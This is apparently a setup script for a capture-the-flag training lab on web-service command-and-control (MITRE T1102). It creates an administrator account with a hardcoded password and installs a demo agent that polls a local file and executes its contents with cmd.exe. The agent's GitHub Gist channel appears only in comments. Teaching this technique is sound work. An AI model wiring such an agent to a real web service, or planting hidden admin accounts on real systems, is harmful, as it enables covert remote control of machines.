#Requires -RunAsAdministrator
$PlayerUsr = "player"; $PlayerPwd = ConvertTo-SecureString "Player@123!" -AsPlainText -Force
$FlagPath  = "C:\Windows\System32\flag_T1102.txt"
$Flag      = "HACKTIFY{WEB_SERVICE_C2_$($env:COMPUTERNAME)}"
if (-not (Get-LocalUser $PlayerUsr -EA SilentlyContinue)) {
    New-LocalUser $PlayerUsr -Password $PlayerPwd -FullName "Player" -PasswordNeverExpires
    Add-LocalGroupMember -Group "Administrators" -Member $PlayerUsr }
Set-Content $FlagPath $Flag
$acl = Get-Acl $FlagPath; $acl.SetAccessRuleProtection($true,$false)
$acl.AddAccessRule((New-Object System.Security.AccessControl.FileSystemAccessRule("Administrators","FullControl","Allow")))
Set-Acl $FlagPath $acl
# Create a demo "web service C2" script using GitHub as the channel
$DemoScript = @'
# T1102 – Web Service C2 Demo (GitHub Gist-based)
# Attacker posts commands to a Gist; agent polls and executes

function Get-C2Command {
    param($GistId = "demo")
    # In a real attack: Invoke-RestMethod "https://api.github.com/gists/$GistId"
    # For demo: simulate reading "command" from a local file
    $cmdFile = "C:\ProgramData\c2_command.txt"
    if (Test-Path $cmdFile) {
        return (Get-Content $cmdFile -Raw).Trim()
    }
    return $null
}

function Send-C2Result {
    param($Output, $GistId = "demo")
    # In a real attack: update Gist with results via API
    # For demo: write to local "results" file
    $Output | Out-File "C:\Users\Public\c2_results.txt" -Append
    Write-Host "[C2-Agent] Result stored"
}

function Start-C2Agent {
    Write-Host "[*] T1102 Web Service C2 Agent starting (polls every 5s)"
    Write-Host "[*] Command source: C:\ProgramData\c2_command.txt"
    Write-Host "[*] Results: C:\Users\Public\c2_results.txt"
    while ($true) {
        $cmd = Get-C2Command
        if ($cmd -and $cmd -ne "noop") {
            Write-Host "[+] Executing: $cmd"
            $out = & cmd.exe /c $cmd 2>&1
            Send-C2Result "$cmd`n$out`n---`n"
        }
        Start-Sleep 5
    }
}
Start-C2Agent
'@
$DemoScript | Set-Content "C:\ProgramData\c2_agent_demo.ps1"
Set-Content "C:\ProgramData\c2_command.txt" "noop"
Set-Content "C:\Users\Public\Desktop\README.txt" @"
=== T1102 Web Service C2 (GitHub/Discord/Slack) ===
Login   : $PlayerUsr / Player@123!
Goal    : Understand how attackers use legitimate web services as C2 channels.
Step 1 : Start agent: powershell -File C:\ProgramData\c2_agent_demo.ps1
Step 2 : Issue command: Set-Content C:\ProgramData\c2_command.txt 'type C:\Windows\System32\flag_T1102.txt'
Step 3 : Results appear in: C:\Users\Public\c2_results.txt
Step 4 : Why it works: traffic to github.com/discord.com is allowed by most firewalls
Flag   : $FlagPath
"@
Write-Host "[+] T1102 setup complete."
